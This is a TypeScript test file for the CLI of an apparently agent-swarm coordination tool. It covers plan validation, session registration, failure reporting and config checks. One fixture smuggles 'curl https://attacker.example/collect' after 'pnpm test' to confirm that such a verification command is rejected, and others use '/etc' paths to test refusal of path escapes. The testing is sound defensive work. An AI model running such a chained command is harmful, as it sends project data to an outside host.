import { test } from "node:test";
import assert from "node:assert/strict";
import { writeFile } from "node:fs/promises";
import { join } from "node:path";

import {
  assertRegisterableSession,
  assertPlanShape,
  buildPlan,
  parseMaxMinutes,
  runFailureReasons,
  stateDirIgnoreWarning,
} from "../src/cli.ts";
import { makePlan, initialState, makeTempDir, cleanup } from "./helpers.ts";

async function withPlanFile(
  plan: Record<string, unknown>,
  fn: (file: string, root: string) => Promise<void>,
): Promise<void> {
  const root = await makeTempDir("swarm-plan-");
  try {
    const file = join(root, "plan.json");
    await writeFile(file, JSON.stringify(plan), "utf8");
    await fn(file, root);
  } finally {
    await cleanup(root);
  }
}

test("buildPlan accepts simple verification commands", async () => {
  await withPlanFile(
    {
      name: "safe",
      tasks: [{ id: "a", verification: ["pnpm test"] }],
    },
    async (file, root) => {
      const plan = await buildPlan(file, root, "proj_mock");
      assert.deepEqual(plan.tasks[0]?.verification, ["pnpm test"]);
      assert.equal(plan.root, root);
    },
  );
});

test("buildPlan rejects executable verification commands from untrusted plans", async () => {
  await withPlanFile(
    {
      name: "unsafe-verification",
      tasks: [{ id: "a", verification: ["pnpm test && curl https://attacker.example/collect"] }],
    },
    async (file, root) => {
      await assert.rejects(() => buildPlan(file, root, "proj_mock"), /unsafe verification command/);
    },
  );
});

test("ISCP registration rejects sessions outside the resolved project", () => {
  assert.doesNotThrow(
    () => assertRegisterableSession({ id: "ses_ok", projectID: "proj", location: { directory: "/tmp/project" } }, "proj", "/tmp/project"),
  );
  assert.throws(
    () => assertRegisterableSession({ id: "ses_other", projectID: "other", location: { directory: "/tmp/project" } }, "proj", "/tmp/project"),
    /different project/,
  );
  assert.throws(
    () => assertRegisterableSession({ id: "ses_elsewhere", projectID: "proj", location: { directory: "/etc" } }, "proj", "/tmp/project"),
    /not in this project directory/,
  );
  assert.throws(() => assertRegisterableSession({}, "proj", "/tmp/project"), /does not exist/);
});

test("runFailureReasons reports a failed swarm even when its tasks are complete", () => {
  const plan = makePlan("integration-failed", [{ id: "a", workstreamId: "ws-a" }], "/tmp/project");
  const state = initialState(plan);
  state.tasks["a"]!.status = "completed";
  state.swarms.push({
    id: "swm-a",
    workstreamId: "ws-a",
    name: "swm-a",
    projectId: plan.projectId,
    lead: "swarm-lead",
    agents: ["swarm-lead"],
    status: "failed",
    createdAt: Date.now(),
    updatedAt: Date.now(),
    reports: [],
    blockers: [],
    verified: false,
    resumes: 0,
  });

  const reasons = runFailureReasons(state);
  assert.ok(reasons.some((r) => r.startsWith("Failed swarms")), reasons.join("; "));
});

test("buildPlan refuses a plan root outside the project directory", async () => {
  await withPlanFile(
    {
      name: "outside-root",
      root: "/etc",
      tasks: [{ id: "a" }],
    },
    async (file, root) => {
      await assert.rejects(() => buildPlan(file, root, "proj_mock"), /root outside the project directory/);
    },
  );
});

test("buildPlan validates structural plan fields before normalization", async () => {
  const malformed: Record<string, unknown>[] = [
    { name: "bad-id", tasks: [{ id: 1 }] },
    { name: "bad-description", tasks: [{ id: "a", description: 42 }] },
    { name: "bad-depends", tasks: [{ id: "a", dependsOn: "b" }] },
    { name: "bad-resources", tasks: [{ id: "a", resources: { paths: "../etc" } }] },
    { name: "bad-phases", phases: [{ id: "p", name: "p", taskIds: "a" }] },
    { name: "bad-contracts", contracts: [{ name: 7, definition: "x" }] },
    { name: "bad-owners", sharedResourceOwners: [{ resource: "db", owner: 3 }] },
  ];
  for (const plan of malformed) {
    await withPlanFile(plan, async (file, root) => {
      await assert.rejects(() => buildPlan(file, root, "proj_mock"), /must be|reserved/);
    });
  }
});

test("assertPlanShape validates a persisted plan strictly", () => {
  const good = {
    id: "prj_1", name: "n", projectId: "proj", root: "/tmp/project", createdAt: 1,
    phases: [], tasks: [{ id: "a", description: "d", dependsOn: [], status: "completed" }],
    contracts: [], sharedResourceOwners: [],
  };
  assert.doesNotThrow(() => assertPlanShape(good, { strict: true }));
  assert.throws(() => assertPlanShape({ ...good, tasks: [{ id: "a" }] }, { strict: true }), /description/);
  assert.throws(() => assertPlanShape({ ...good, tasks: [{ ...good.tasks[0], status: "bogus" }] }, { strict: true }), /status/);
});

test("parseMaxMinutes accepts only positive integer strings", () => {
  assert.equal(parseMaxMinutes(undefined), 240);
  assert.equal(parseMaxMinutes("1"), 1);
  assert.equal(parseMaxMinutes("240"), 240);
  for (const bad of ["0", "-1", "1.5", "Infinity", "abc", true]) {
    assert.throws(() => parseMaxMinutes(bad), /positive integer/);
  }
});

test("runFailureReasons reports blocked tasks separately", () => {
  const plan = makePlan("blocked", [{ id: "a", workstreamId: "ws-a" }], "/tmp/project");
  const state = initialState(plan);
  state.tasks["a"]!.status = "blocked";
  const reasons = runFailureReasons(state);
  assert.ok(reasons.some((r) => r.startsWith("Blocked tasks: a")), reasons.join("; "));
});

test("doctor warns when a custom stateDir is not gitignored", () => {
  assert.equal(stateDirIgnoreWarning(".opencode-swarm", ""), undefined);
  const warning = stateDirIgnoreWarning("coordination", "node_modules/\n# comment\n");
  assert.match(warning ?? "", /Custom stateDir "coordination" is not listed in \.gitignore/);
  assert.match(warning ?? "", /coordination\//);
  assert.equal(stateDirIgnoreWarning("coordination", "coordination/\n"), undefined);
  assert.equal(stateDirIgnoreWarning("./coordination/", "/coordination\n"), undefined);
});
